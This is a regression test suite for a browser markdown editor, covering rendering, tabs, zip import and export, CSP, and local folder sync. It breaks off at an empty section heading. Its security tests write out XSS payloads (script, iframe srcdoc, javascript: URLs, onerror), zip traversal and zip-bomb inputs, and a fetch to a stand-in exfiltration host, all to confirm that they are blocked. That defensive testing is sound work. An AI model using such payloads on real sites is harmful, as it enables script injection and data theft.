// Regression suite for index.html — run via tests/run-tests.sh (headless Chrome).
// run-tests.sh injects this file after the app's own <script>, so every app global
// (S, openFile, mdToHtml, quill, …) is reachable. Tests run sequentially against one
// live app instance; results are written to <pre id="TEST-RESULTS">.

(() => {
  const tests   = [];
  const test    = (name, fn, opts = {}) => tests.push({ name, fn, ...opts });
  const wait    = ms => new Promise(r => setTimeout(r, ms));
  const assert  = (cond, msg) => { if (!cond) throw new Error(msg); };
  // Poll for async work (e.g. JSZip import) instead of guessing a fixed delay
  const waitFor = async (cond, ms = 5000) => {
    for (const end = Date.now() + ms; Date.now() < end; await wait(25)) if (cond()) return;
    throw new Error('timed out waiting for ' + cond.toString().slice(0, 80));
  };
  const errors  = [];
  const alerts  = [];

  window.__pwned = [];                                   // exploit payloads push their id here
  window.addEventListener('error', e => errors.push(e.message));
  window.alert   = m => alerts.push(String(m));          // headless must never block on a dialog
  window.confirm = () => true;

  // ── Helpers (use the same code paths as the real UI) ─────────────────────
  let seq = 0;
  const newFile = htmlContent => {
    const f = { id: 'test' + (++seq), name: 'test' + seq + '.md', folderId: null, htmlContent, lastModified: 0 };
    S.files.push(f); openFile(f.id);
    return f;
  };
  const openMd     = md   => newFile(mdToHtml(md));      // = import / drag-drop / zip import path
  const openStored = html => newFile(html);              // = HTML already stored in the workspace
  const editorHtml = ()   => quill.root.innerHTML;
  const mdPane     = ()   => document.getElementById('md-textarea');
  async function mdPaneEdit(md) {                        // = user typing in the markdown pane
    mdPane().value = md;
    mdPane().dispatchEvent(new Event('input'));
    await wait(800);                                     // > 600ms md→quill debounce
  }
  const payload = id => `<script>top.__pwned.push('${id}')<\/script>`;
  const jsUrl   = id => `javascript:top.__pwned.push('${id}')`;
  const notExecuted = id => assert(!__pwned.includes(id), `payload ${id} EXECUTED`);
  // An "uploaded file" JSZip can read without a Blob read: in headless Chrome's virtual
  // time, Blob reads can outlast waitFor and land in the next test.
  const asUpload = (bytes, name) => Object.assign(bytes, { name, size: bytes.length });

  // ═════════════════════════════════════════════════════════════════════════
  // SECURITY — every payload here executed before the DOMPurify fix
  // ═════════════════════════════════════════════════════════════════════════
  test('xss: iframe srcdoc inside HTML table (file open)', async () => {
    openMd(`<table><tr><td><iframe srcdoc="${payload('S1')}"></iframe></td></tr></table>`);
    await wait(500); notExecuted('S1');
  });

  test('xss: iframe srcdoc inside GFM table cell (file open)', async () => {
    openMd(`| a |\n|---|\n| <iframe srcdoc="${payload('S2')}"></iframe> |`);
    await wait(500); notExecuted('S2');
  });

  test('xss: iframe srcdoc typed into markdown pane', async () => {
    openStored('<p>hello</p>');
    await mdPaneEdit(`hello\n\n<iframe srcdoc="${payload('S3')}"></iframe>`);
    await wait(300); notExecuted('S3');
  });

  test('xss: javascript: URL with leading space', async () => {
    openMd(`<table><tr><td><iframe src=" ${jsUrl('S4')}"></iframe></td></tr></table>`);
    await wait(500); notExecuted('S4');
  });

  test('xss: javascript: URL with tab inside scheme', async () => {
    openMd(`<table><tr><td><iframe src="java&#9;script:top.__pwned.push('S5')"></iframe></td></tr></table>`);
    await wait(500); notExecuted('S5');
  });

  test('xss: escaped HTML text stays text through turndown round trip', async () => {
    const shown = `<iframe srcdoc="${payload('S6')}"></iframe>`;
    const asText = shown.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
    openStored(`<p>Example: ${asText}</p>`);
    await wait(200); syncMdPane();
    assert(mdPane().value.includes('\\<iframe'), 'markdown pane did not escape "<iframe": ' + mdPane().value.slice(0, 80));
    await mdPaneEdit(mdPane().value + ' ');
    await wait(300);
    notExecuted('S6');
    assert(editorHtml().includes('&lt;iframe'), 'text was not preserved as visible text');
  });

  test('xss: stored raw HTML with <img onerror> (initQuill converter)', async () => {
    openStored(`<p>x<img src="x:" onerror="top.__pwned.push('S7')"></p>`);
    await wait(500); notExecuted('S7');
  });

  test('xss: stored table HTML is re-sanitized by TableBlot', async () => {
    openStored(`<table><tbody><tr><td>cell<iframe srcdoc="${payload('S8')}"></iframe></td></tr></tbody></table>`);
    await wait(500); notExecuted('S8');
    assert(!editorHtml().includes('<iframe'), 'iframe survived inside table');
    assert(editorHtml().includes('cell'), 'table text lost');
  });

  test('xss: javascript: link is neutralised in reading mode', async () => {
    openMd(`<table><tr><td><a href=" ${jsUrl('S9')}">Read more</a></td></tr></table>`);
    await wait(200);
    toggleReadingMode();
    try { quill.root.querySelector('a')?.click(); await wait(300); }
    finally { toggleReadingMode(); }
    notExecuted('S9');
  });

  test('xss: sanitizer strips active/obscure vectors', () => {
    const cases = {
      'svg xlink:href':  '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
      'object data':     '<object data="javascript:alert(1)"></object>',
      'form action':     '<form action="https://evil.example"><input type="password"></form>',
      'script':          '<script>alert(1)</script>',
      'event handler':   '<p onclick="alert(1)">x</p>',
      'embed':           '<embed src="https://evil.example/x.swf">',
      'data: link':      '<a href="data:text/html,<script>alert(1)</script>">x</a>',
    };
    for (const [label, html] of Object.entries(cases)) {
      const out = mdToHtml(html);
      assert(!/<(svg|object|form|input|script|embed|iframe)\b|onclick|javascript:|data:text/i.test(out), `${label} survived: ${out}`);
    }
  });

  test('zip export: folder names cannot produce traversal paths', async () => {
    S.folders.push({ id: 'zdot', name: '..', parentId: null, collapsed: false },
                   { id: 'zsub', name: 'a/../b', parentId: 'zdot', collapsed: false });
    S.files.push({ id: 'zfile', name: 'z.md', folderId: 'zsub', htmlContent: '<p>z</p>', lastModified: 0 });
    const bytes = await captureExport();
    const paths = Object.keys((await JSZip.loadAsync(bytes)).files);
    assert(paths.every(p => !p.split('/').some(seg => seg === '..' || seg === '.')), 'traversal segment in ' + paths.join(', '));
    assert(paths.includes('_/a_.._b/z.md'), 'unexpected path: ' + paths.join(', '));
    S.folders = S.folders.filter(f => !f.id.startsWith('z'));
    S.files   = S.files.filter(f => f.id !== 'zfile');
  });

  test('import: oversize files are rejected', () => {
    const before = S.files.length;
    alerts.length = 0;
    handleImportMd({ target: { files: [{ name: 'big.md', size: MAX_MD_BYTES + 1 }], value: 'x' } });
    handleImportWorkspace({ target: { files: [{ name: 'big.zip', size: MAX_ZIP_BYTES + 1 }], value: 'x' } });
    assert(S.files.length === before, 'oversize file was imported');
    assert(alerts.length === 2 && alerts.every(a => a.includes('too large')), 'expected two "too large" alerts, got ' + JSON.stringify(alerts));
  });

  // ═════════════════════════════════════════════════════════════════════════
  // RENDERING / BEHAVIOUR
  // ═════════════════════════════════════════════════════════════════════════
  const SAMPLE = [
    '# Title', '## Sub', '### Third',
    'Some **bold**, *italic*, `code`, ==highlight==.',
    '- a\n- b', '1. one\n2. two',
    '> quoted **text**',
    '```\nconst x = 1 < 2;\n```',
    '---',
    '| Col | Other |\n|---|---|\n| **b** | [lnk](https://example.org) |',
    '[https](https://example.org) [mail](mailto:a@b.c)',
    '![img](https://example.org/p.png)',
    'math: x < 5 and a<b',
  ].join('\n\n');
  let sampleHtml = '';

  test('render: headings h1–h3', async () => {
    openMd(SAMPLE); await wait(200); sampleHtml = editorHtml();
    assert(/<h1>Title<\/h1>/.test(sampleHtml) && /<h2>Sub<\/h2>/.test(sampleHtml) && /<h3>Third<\/h3>/.test(sampleHtml), sampleHtml.slice(0, 120));
  });
  test('render: bold / italic / inline code', () => {
    assert(/<strong>bold<\/strong>/.test(sampleHtml) && /<em>italic<\/em>/.test(sampleHtml) && /<code>code<\/code>/.test(sampleHtml), 'inline formats missing');
  });
  test('render: ==highlight== → <mark>', () => assert(/<mark>highlight<\/mark>/.test(sampleHtml), 'mark missing'));
  test('render: bullet + ordered lists', () => assert(/<ul>.*<li>a<\/li>/s.test(sampleHtml) && /<ol>.*<li>one<\/li>/s.test(sampleHtml), 'lists missing'));
  test('render: blockquote keeps inline formatting', () => assert(/<blockquote>quoted <strong>text<\/strong><\/blockquote>/.test(sampleHtml), 'blockquote wrong'));
  test('render: code block keeps "<"', () => assert(/class="ql-syntax"/.test(sampleHtml) && sampleHtml.includes('1 &lt; 2'), 'code block wrong'));
  test('render: horizontal rule', () => assert(/<hr>/.test(sampleHtml), 'hr missing'));
  test('render: table with bold + link inside', () => assert(/<table>.*<strong>b<\/strong>.*href="https:\/\/example.org".*<\/table>/s.test(sampleHtml), 'table wrong'));
  test('render: absolute + mailto links kept', () => {
    // Relative / protocol-less links are not asserted: under file:// Quill resolves them to
    // the file: scheme and rewrites to about:blank. They work on https hosting.
    assert(sampleHtml.includes('href="https://example.org"') && sampleHtml.includes('href="mailto:a@b.c"'), 'links missing');
  });
  test('render: remote image', () => assert(sampleHtml.includes('src="https://example.org/p.png"'), 'image missing'));
  test('render: plain text "<" is preserved', () => assert(sampleHtml.includes('x &lt; 5 and a&lt;b'), 'text with < mangled'));

  test('render: nested list indent survives reopen', async () => {
    const f = openStored('<ul><li>top</li><li class="ql-indent-1">nested</li></ul>');
    await wait(100);
    openStored('<p>other</p>'); await wait(100);
    switchTab(f.id); await wait(100);
    assert(editorHtml().includes('ql-indent-1'), 'indent class lost: ' + editorHtml());
  });

  test('render: ~~strike~~ shows strikethrough', async () => {
    openMd('a ~~gone~~ b'); await wait(100);
    assert(/<s>gone<\/s>/.test(editorHtml()), 'strike lost: ' + editorHtml());
  }, { known: 'pre-existing: Quill has no matcher for marked\'s <del>' });

  test('markdown pane: shows markdown for the open file', async () => {
    openMd('# Head\n\nBody **b**'); await wait(100); syncMdPane();
    assert(mdPane().value === '# Head\n\nBody **b**', 'got: ' + JSON.stringify(mdPane().value));
  });

  test('markdown pane: "x < 5" round-trips unescaped', async () => {
    openMd('x < 5'); await wait(100); syncMdPane();
    assert(mdPane().value === 'x < 5', 'got: ' + JSON.stringify(mdPane().value));
  });

  test('markdown pane: edit syncs to editor + file, no loop', async () => {
    const f = openMd('start'); await wait(100); syncMdPane();
    await mdPaneEdit('start\n\nadded **line**\n\n| a |\n|---|\n| 1 |\n\n==hl==');
    const h = editorHtml();
    assert(/added <strong>line<\/strong>/.test(h) && /<table>/.test(h) && /<mark>hl<\/mark>/.test(h), 'editor not updated: ' + h);
    assert(f.htmlContent.includes('added <strong>line</strong>'), 'file.htmlContent not updated');
    const md = mdPane().value;
    await wait(400);
    assert(mdPane().value === md, 'markdown pane changed on its own (sync loop)');
  });

  test('tabs: user edits survive switching tabs', async () => {
    const a = openMd('alpha'); await wait(100);
    quill.insertText(quill.getLength() - 1, ' EDITED', 'user');
    openMd('beta'); await wait(100);
    switchTab(a.id); await wait(100);
    assert(editorHtml().includes('alpha EDITED'), 'edit lost: ' + editorHtml());
  });

  test('export: current file → markdown', async () => {
    openMd('# Doc\n\n- item\n\n==hl=='); await wait(100);
    flushContent();
    const md = htmlToMd(getFile(S.activeTab).htmlContent);
    assert(md === '# Doc\n\n*   item\n\n==hl==','got: ' + JSON.stringify(md));
  });

  test('workspace: zip export → import round trip keeps folders + content', async () => {
    S.folders = [{ id: 'rf', name: 'notes', parentId: null, collapsed: false },
                 { id: 'rs', name: 'sub', parentId: 'rf', collapsed: false }];
    S.files   = [{ id: 'r1', name: 'root.md', folderId: null, htmlContent: '<h1>Root</h1>', lastModified: 0 },
                 { id: 'r2', name: 'deep.md', folderId: 'rs', htmlContent: '<p><strong>deep</strong></p>', lastModified: 0 }];
    S.openTabs = []; S.activeTab = null; quill = null;
    const bytes = await captureExport();
    handleImportWorkspace({ target: { files: [asUpload(bytes, 'ws.zip')], value: '' } });
    await waitFor(() => S.files.length === 2 && S.files.every(f => !f.id.startsWith('r')));
    const deep = S.files.find(f => f.name === 'deep.md');
    assert(S.files.length === 2 && deep, 'files: ' + S.files.map(f => f.name));
    const sub = getFolder(deep.folderId);
    assert(sub?.name === 'sub' && getFolder(sub.parentId)?.name === 'notes', 'folder structure lost');
    assert(deep.htmlContent.includes('<strong>deep</strong>'), 'content lost: ' + deep.htmlContent);
  });

  test('zip import: ".." segments are dropped', async () => {
    const zip = new JSZip();
    zip.file('../../evil.md', 'x');
    zip.file('a/./../b.md', 'y');
    handleImportWorkspace({ target: { files: [asUpload(await zip.generateAsync({ type: 'uint8array' }), 'e.zip')], value: '' } });
    await waitFor(() => S.files.length === 2 && !S.files.some(f => f.name === 'root.md'));
    assert(S.folders.every(f => f.name !== '..' && f.name !== '.'), 'folders: ' + S.folders.map(f => f.name));
    assert(S.files.map(f => f.name).sort().join() === 'b.md,evil.md', 'files: ' + S.files.map(f => f.name));
  });

  // ═════════════════════════════════════════════════════════════════════════
  // FILE PANE — deletes, tabs, "sort by last edit", zip safety
  // ═════════════════════════════════════════════════════════════════════════
  const tabNames = () => [...document.querySelectorAll('#tabbar .tab-name')].map(t => t.textContent);
  const paneWorkspace = () => {
    S.folders = [{ id: 'pf1', name: 'Work', parentId: null, collapsed: false },
                 { id: 'pf2', name: 'Deep', parentId: 'pf1', collapsed: false }];
    S.files   = [{ id: 'pa', name: 'a.md', folderId: 'pf1', htmlContent: '<p>A</p>', lastModified: 1 },
                 { id: 'pb', name: 'b.md', folderId: null,  htmlContent: '<p>B</p>', lastModified: 2 },
                 { id: 'pc', name: 'c.md', folderId: 'pf2', htmlContent: '<p>C</p>', lastModified: 3 }];
    S.openTabs = []; S.activeTab = null; quill = null;
    openFile('pa'); openFile('pc'); openFile('pb');
  };

  test('file pane: deleting a folder closes the tabs of every note inside it', async () => {
    paneWorkspace();                        // tabs a, c, b; b (outside the folder) active
    deleteFolder('pf1');
    assert(S.openTabs.join() === 'pb', 'openTabs: ' + S.openTabs);
    assert(tabNames().join() === 'b.md', 'tab bar: ' + tabNames());
    assert(S.activeTab === 'pb' && editorHtml().includes('B'), 'active note changed');
    assert(!S.folders.length || S.folders.every(f => f.id !== 'pf2'), 'subfolder left behind');
  });

  test('file pane: deleting the folder of the open note switches to a remaining tab', async () => {
    paneWorkspace();
    switchTab('pc');                        // active note is inside Work/Deep
    deleteFolder('pf1');
    assert(S.activeTab === 'pb', 'activeTab: ' + S.activeTab);
    assert(!document.getElementById('empty-state') && editorHtml().includes('B'), 'editor not on b.md');
    assert(tabNames().join() === 'b.md', 'tab bar: ' + tabNames());
  });

  test('file pane: deleting the last open note shows the empty state', async () => {
    paneWorkspace();
    deleteFile('pa'); deleteFile('pc'); deleteFile('pb');
    assert(S.activeTab === null && !S.openTabs.length && !tabNames().length, 'tabs left: ' + tabNames());
    assert(document.getElementById('empty-state'), 'no empty state');
    assert(!S.files.length, 'files: ' + S.files.map(f => f.name));
  });

  test('file pane: opening and switching tabs does not count as an edit', async () => {
    paneWorkspace();
    switchTab('pa'); switchTab('pc'); closeTab('pc');
    assert(getFile('pa').lastModified === 1 && getFile('pb').lastModified === 2, 'lastModified bumped by tab switching');
    switchTab('pa');
    quill.insertText(0, 'x', 'user');
    assert(getFile('pa').lastModified > 3, 'a real edit was not stamped');
    flushContent();
    _treeSort = 'recent';
    assert(sortItems(S.files).map(f => f.id)[0] === 'pa', 'recent sort not led by the edited note');
    _treeSort = 'manual';
  });

  test('zip export: same-named notes in one folder are both kept', async () => {
    S.folders = [{ id: 'zf', name: 'Dup', parentId: null, collapsed: false },
                 { id: 'ze', name: 'Empty', parentId: 'zf', collapsed: false }];
    S.files   = [{ id: 'z1', name: 'same.md', folderId: 'zf', htmlContent: '<p>first</p>',  lastModified: 0 },
                 { id: 'z2', name: 'same.md', folderId: 'zf', htmlContent: '<p>second</p>', lastModified: 0 }];
    S.openTabs = []; S.activeTab = null; quill = null;
    const zip = await JSZip.loadAsync(await captureExport());
    const names = Object.keys(zip.files).sort();
    assert(names.includes('Dup/same.md') && names.includes('Dup/same (2).md'), 'zip: ' + names);
    const texts = await Promise.all(['Dup/same.md', 'Dup/same (2).md'].map(n => zip.file(n).async('string')));
    assert(texts.sort().join() === 'first,second', 'contents: ' + texts);
    assert(names.includes('Dup/Empty/'), 'empty folder missing from zip: ' + names);
  });

  test('zip import: empty folders survive the round trip', async () => {
    S.folders = [{ id: 'ef', name: 'Keep me', parentId: null, collapsed: false }];
    S.files   = [{ id: 'e1', name: 'n.md', folderId: null, htmlContent: '<p>n</p>', lastModified: 0 }];
    S.openTabs = []; S.activeTab = null; quill = null;
    const bytes = await captureExport();
    handleImportWorkspace({ target: { files: [asUpload(bytes, 'ws.zip')], value: '' } });
    await waitFor(() => S.files.length === 1 && S.files[0].id !== 'e1');
    assert(S.folders.map(f => f.name).join() === 'Keep me', 'folders: ' + S.folders.map(f => f.name));
  });

  test('zip import: asks first, and cancelling keeps the workspace', async () => {
    S.folders = []; S.files = [{ id: 'k1', name: 'keep.md', folderId: null, htmlContent: '<p>k</p>', lastModified: 0 }];
    const zip = new JSZip(); zip.file('other.md', 'o');
    const bytes = await zip.generateAsync({ type: 'uint8array' });
    const realConfirm = window.confirm, asked = [];
    window.confirm = m => { asked.push(m); return false; };
    try { handleImportWorkspace({ target: { files: [asUpload(bytes, 'x.zip')], value: '' } }); }
    finally { window.confirm = realConfirm; }
    await wait(300);
    assert(asked.length === 1 && /Replace your 1 note/.test(asked[0]), 'confirm: ' + asked);
    assert(S.files.length === 1 && S.files[0].id === 'k1', 'workspace replaced after cancel');
  });

  test('zip import: a note that unpacks past the cap is refused, workspace kept', async () => {
    S.folders = []; S.files = [{ id: 'k2', name: 'keep.md', folderId: null, htmlContent: '<p>k</p>', lastModified: 0 }];
    const zip = new JSZip();
    zip.file('small.md', 'fine');
    zip.file('bomb.md', 'a'.repeat(MAX_MD_BYTES + 1));     // compresses to a few KB
    const bytes = await zip.generateAsync({ type: 'uint8array', compression: 'DEFLATE' });
    alerts.length = 0;
    handleImportWorkspace({ target: { files: [asUpload(bytes, 'bomb.zip')], value: '' } });
    await waitFor(() => alerts.length, 15000);
    assert(/Import failed: "bomb\.md" unpacks to more than 10 MB/.test(alerts[0]), 'alert: ' + alerts);
    assert(S.files.length === 1 && S.files[0].id === 'k2', 'workspace changed: ' + S.files.map(f => f.name));
  });

  test('zip import: the size check counts unpacked bytes, not the header', async () => {
    const zip = await JSZip.loadAsync(await new JSZip().file('a.md', 'x'.repeat(100)).generateAsync({ type: 'uint8array' }));
    const entry = zip.file('a.md');
    let err = null;
    await zipEntryText(entry, 99).catch(e => { err = e; });
    assert(err && /unpacks to more than/.test(err.message), 'expected a size error, got ' + err);
    assert(await zipEntryText(entry, 100) === 'x'.repeat(100), 'exact-size entry should be read');
  });

  test('zip import: too many entries is refused, workspace kept', async () => {
    S.folders = []; S.files = [{ id: 'k3', name: 'keep.md', folderId: null, htmlContent: '<p>k</p>', lastModified: 0 }];
    const zip = new JSZip();
    for (let i = 0; i <= MAX_ZIP_ENTRIES; i++) zip.file(`n${i}.md`, '');
    const bytes = await zip.generateAsync({ type: 'uint8array' });
    alerts.length = 0;
    handleImportWorkspace({ target: { files: [asUpload(bytes, 'many.zip')], value: '' } });
    await waitFor(() => alerts.length, 15000);
    assert(/entries \(limit/.test(alerts[0]), 'alert: ' + alerts);
    assert(S.files.length === 1 && S.files[0].id === 'k3', 'workspace changed');
  });

  // ═════════════════════════════════════════════════════════════════════════
  // CONTENT SECURITY POLICY — second barrier behind DOMPurify
  // ═════════════════════════════════════════════════════════════════════════
  test('csp: web images in a note are blocked (no tracking pixels)', async () => {
    const blocked = [];
    const onViolation = e => blocked.push(e.effectiveDirective + ' ' + e.blockedURI);
    document.addEventListener('securitypolicyviolation', onViolation);
    try {
      openMd('![pixel](https://tracker.example.com/p.png)');
      await waitFor(() => blocked.length, 3000);
    } finally { document.removeEventListener('securitypolicyviolation', onViolation); }
    assert(blocked.some(b => b.startsWith('img-src') && b.includes('tracker.example.com')), 'not blocked: ' + blocked);
    assert(editorHtml().includes('tracker.example.com'), 'image link should stay in the note');
  });

  test('csp: fetch to another origin, frames and plugins are refused', async () => {
    const meta = document.querySelector('meta[http-equiv="Content-Security-Policy"]')?.content || '';
    for (const d of ["object-src 'none'", "frame-src 'none'", "base-uri 'none'", "form-action 'none'", "connect-src 'self'"])
      assert(meta.includes(d), 'CSP missing ' + d + ': ' + meta);
    assert(!/img-src[^;]*(https?:|\*)/.test(meta), 'img-src allows web images: ' + meta);
    let refused = false;
    await fetch('https://exfil.example.com/?d=1').catch(() => { refused = true; });
    assert(refused, 'cross-origin fetch was allowed');
  });

  test('esc() escapes single quotes too', () => {
    assert(esc(`a'b"<c>&`) === 'a&#39;b&quot;&lt;c&gt;&amp;', 'got ' + esc(`a'b"<c>&`));
  });

  // ═════════════════════════════════════════════════════════════════════════
  // LOCAL FOLDER SYNC — runs against an in-memory stand-in for the File System
  // Access API (FileSystemDirectoryHandle / FileSystemFileHandle subset the app uses)
  // ═════════════════════════════════════════════════════════════════════════
  const fsErr = name => new DOMException(name, name);
  function memFile(name, text = '') {
    const h = { kind: 'file', name, text,
      // Plain object, not a File: real Blob reads race headless Chrome's virtual clock
      async getFile() { return { name, size: h.text.length, text: async () => h.text }; },
      async createWritable() { let buf = ''; return { write: async s => { buf += s; }, close: async () => { h.text = buf; } }; },
      async isSameEntry(o) { return o === h; } };
    return h;
  }
  function memDir(name = 'linked') {
    const kids = new Map();
    const h = { kind: 'directory', name, kids,
      async *entries() { for (const e of [...kids]) yield e; },
      async getDirectoryHandle(n, o = {}) {
        let c = kids.get(n);
        if (!c) { if (!o.create) throw fsErr('NotFoundError'); kids.set(n, c = memDir(n)); }
        if (c.kind !== 'directory') throw fsErr('TypeMismatchError');
        return c;
      },
      async getFileHandle(n, o = {}) {
        let c = kids.get(n);
        if (!c) { if (!o.create) throw fsErr('NotFoundError'); kids.set(n, c = memFile(n)); }
        if (c.kind !== 'file') throw fsErr('TypeMismatchError');
        return c;
      },
      async removeEntry(n, o = {}) {
        const c = kids.get(n);
        if (!c) throw fsErr('NotFoundError');
        if (c.kind === 'directory' && c.kids.size && !o.recursive) throw fsErr('InvalidModificationError');
        kids.delete(n);
      },
      async isSameEntry(o) { return o === h; } };
    return h;
  }
  // Sorted list of every path on the fake disk; directories end in "/"
  const diskList = (dir, pre = '') => [...dir.kids].flatMap(([n, c]) =>
    c.kind === 'directory' ? [pre + n + '/', ...diskList(c, pre + n + '/')] : [pre + n]).sort();
  const diskPut = (dir, path, text) => {
    const parts = path.split('/'), name = parts.pop();
    for (const p of parts) { if (!dir.kids.has(p)) dir.kids.set(p, memDir(p)); dir = dir.kids.get(p); }
    dir.kids.set(name, memFile(name, text));
  };
  const diskGet = (dir, path) => path.split('/').reduce((d, p) => d?.kids?.get(p), dir)?.text;
  // Wait for the debounced full sync that renames/moves/deletes schedule
  const syncSettled = async () => { await wait(450); await waitFor(() => !_syncAllRunning); };
  const resetWorkspace = (folders = [], files = []) => {
    if (_syncActive || _syncHandle) disconnectSync();
    delete window.FileSystemObserver;            // the real observer rejects our stand-in handles
    S.folders = folders; S.files = files; S.openTabs = []; S.activeTab = null; quill = null;
  };
  const sameList = (got, want) => assert(got.join() === want.join(), 'disk: ' + got.join(' , ') + '\n      want: ' + want.join(' , '));
  // Answer the app's rename modal the way a user would
  const answerModal = value => { document.getElementById('_mi').value = value; document.getElementById('_mo').click(); };

  test('sync: folder tree is mirrored into subfolders on disk', async () => {
    resetWorkspace(
      [{ id: 'sf1', name: 'Notes', parentId: null, collapsed: false },
       { id: 'sf2', name: 'Work', parentId: 'sf1', collapsed: false }],
      [{ id: 's1', name: 'top.md', folderId: null, htmlContent: '<p>top</p>', lastModified: 0 },
       { id: 's2', name: 'plan.md', folderId: 'sf2', htmlContent: '<p>plan</p>', lastModified: 0 },
       { id: 's3', name: 'top.md', folderId: 'sf1', htmlContent: '<p>other top</p>', lastModified: 0 }]);
    const disk = memDir();
    await connectSync(disk);
    sameList(diskList(disk), ['Notes/', 'Notes/Work/', 'Notes/Work/plan.md', 'Notes/top.md', 'top.md']);
    assert(diskGet(disk, 'Notes/Work/plan.md') === 'plan', 'content: ' + diskGet(disk, 'Notes/Work/plan.md'));
    assert(diskGet(disk, 'Notes/top.md') === 'other top', 'same name in another folder was overwritten');
    disconnectSync();
  });

  test('sync: connecting imports subfolders as folders', async () => {
    resetWorkspace();
    const disk = memDir();
    diskPut(disk, 'a.md', '# A');
    diskPut(disk, 'Projects/Q1/b.md', '# B');
    diskPut(disk, '.obsidian/skip.md', 'hidden');
    diskPut(disk, 'Projects/notes.txt', 'not markdown');
    await connectSync(disk);
    const b = S.files.find(f => f.name === 'b.md');
    assert(S.files.length === 2 && b, 'files: ' + S.files.map(f => f.name));
    assert(folderPath(b.folderId) === 'Projects / Q1', 'b.md folder: ' + folderPath(b.folderId));
    await syncAllFiles();
    sameList(diskList(disk), ['.obsidian/', '.obsidian/skip.md', 'Projects/', 'Projects/Q1/', 'Projects/Q1/b.md', 'Projects/notes.txt', 'a.md']);
    assert(S.files.length === 2, 'scan duplicated files: ' + S.files.map(f => f.name));
    disconnectSync();
  });

  test('sync: renaming a file renames it on disk and it is not re-imported', async () => {
    resetWorkspace([], [{ id: 's1', name: 'old.md', folderId: null, htmlContent: '<p>keep me</p>', lastModified: 0 }]);
    const disk = memDir();
    await connectSync(disk);
    promptRenameFile('s1'); answerModal('new');
    await syncSettled();
    sameList(diskList(disk), ['new.md']);
    assert(diskGet(disk, 'new.md') === 'keep me', 'content: ' + diskGet(disk, 'new.md'));
    await syncAllFiles();                       // the 60 s poll: scans for "new" files
    assert(S.files.map(f => f.name).join() === 'new.md', 'files: ' + S.files.map(f => f.name));
    disconnectSync();
  });

  test('sync: deleting a file deletes it on disk and it stays deleted', async () => {
    resetWorkspace([], [{ id: 's1', name: 'a.md', folderId: null, htmlContent: '<p>a</p>', lastModified: 0 },
                        { id: 's2', name: 'b.md', folderId: null, htmlContent: '<p>b</p>', lastModified: 0 }]);
    const disk = memDir();
    await connectSync(disk);
    deleteFile('s1');
    // Even before the removal reaches disk, an inbound scan must not bring it back
    await _importNewFilesFromFolder();
    assert(!S.files.some(f => f.name === 'a.md'), 'deleted file was re-imported before removal');
    await syncSettled();
    sameList(diskList(disk), ['b.md']);
    await syncAllFiles();
    assert(S.files.map(f => f.name).join() === 'b.md', 'files: ' + S.files.map(f => f.name));
    disconnectSync();
  });

  test('sync: deleting a folder removes its files and empty directories only', async () => {
    resetWorkspace(
      [{ id: 'sf1', name: 'Old', parentId: null, collapsed: false },
       { id: 'sf2', name: 'Deep', parentId: 'sf1', collapsed: false },
       { id: 'sf3', name: 'Keep', parentId: null, collapsed: false }],
      [{ id: 's1', name: 'x.md', folderId: 'sf1', htmlContent: '<p>x</p>', lastModified: 0 },
       { id: 's2', name: 'y.md', folderId: 'sf2', htmlContent: '<p>y</p>', lastModified: 0 },
       { id: 's3', name: 'z.md', folderId: 'sf3', htmlContent: '<p>z</p>', lastModified: 0 }]);
    const disk = memDir();
    await connectSync(disk);
    diskPut(disk, 'Keep/photo.png', 'not ours');   // a user file next to a synced one
    deleteFolder('sf1');
    deleteFile('s3');
    await syncSettled();
    sameList(diskList(disk), ['Keep/', 'Keep/photo.png']);
    disconnectSync();
  });

  test('sync: moving a file or renaming a folder moves it on disk', async () => {
    resetWorkspace(
      [{ id: 'sf1', name: 'A', parentId: null, collapsed: false },
       { id: 'sf2', name: 'B', parentId: null, collapsed: false }],
      [{ id: 's1', name: 'n.md', folderId: 'sf1', htmlContent: '<p>n</p>', lastModified: 0 },
       { id: 's2', name: 'm.md', folderId: 'sf2', htmlContent: '<p>m</p>', lastModified: 0 }]);
    const disk = memDir();
    await connectSync(disk);
    moveItem('file', 's1', 'file', 's2', 'sf2', false); scheduleSyncAll();   // = drag n.md under m.md
    await syncSettled();
    sameList(diskList(disk), ['B/', 'B/m.md', 'B/n.md']);
    promptRenameFolder('sf2'); answerModal('C');
    await syncSettled();
    sameList(diskList(disk), ['C/', 'C/m.md', 'C/n.md']);
    await syncAllFiles();
    assert(S.files.length === 2 && S.folders.length === 2, 'scan re-imported: ' + S.files.map(f => f.name) + ' / ' + S.folders.map(f => f.name));
    disconnectSync();
  });

  test('sync: swapping two file names keeps both files', async () => {
    resetWorkspace([], [{ id: 's1', name: 'one.md', folderId: null, htmlContent: '<p>first</p>', lastModified: 0 },
                        { id: 's2', name: 'two.md', folderId: null, htmlContent: '<p>second</p>', lastModified: 0 }]);
    const disk = memDir();
    await connectSync(disk);
    getFile('s1').name = 'tmp.md'; getFile('s2').name = 'one.md'; getFile('s1').name = 'two.md';
    await syncAllFiles();
    sameList(diskList(disk), ['one.md', 'two.md']);
    assert(diskGet(disk, 'one.md') === 'second' && diskGet(disk, 'two.md') === 'first',
      'one.md=' + diskGet(disk, 'one.md') + ' two.md=' + diskGet(disk, 'two.md'));
    disconnectSync();
  });

  test('sync: a new file added on disk in a subfolder is imported once', async () => {
    resetWorkspace();
    const disk = memDir();
    await connectSync(disk);
    diskPut(disk, 'Inbox/idea.md', 'idea');
    await syncAllFiles();
    await syncAllFiles();
    const idea = S.files.filter(f => f.name === 'idea.md');
    assert(idea.length === 1 && folderPath(idea[0].folderId) === 'Inbox', 'files: ' + S.files.map(f => folderPath(f.folderId) + '/' + f.name));
    disconnectSync();
  });

  test('sync: re-linking the same folder keeps the disk content of matching files', async () => {
    resetWorkspace([], [{ id: 's1', name: 'a.md', folderId: null, htmlContent: '<p>v1</p>', lastModified: 0 },
                        { id: 's2', name: 'b.md', folderId: null, htmlContent: '<p>b</p>', lastModified: 0 }]);
    const disk = memDir();
    await connectSync(disk);
    _syncActive = false;                         // = permission lost; button shows "reconnect"
    disk.kids.get('a.md').text = 'v2 edited elsewhere';
    await connectSync(disk);
    await wait(100);
    assert(diskGet(disk, 'a.md') === 'v2 edited elsewhere', 'a.md on disk: ' + JSON.stringify(diskGet(disk, 'a.md')));
    assert(diskGet(disk, 'b.md') === 'b', 'b.md on disk: ' + JSON.stringify(diskGet(disk, 'b.md')));
    disconnectSync();
  });

  // ── Sync panel in the file pane ──
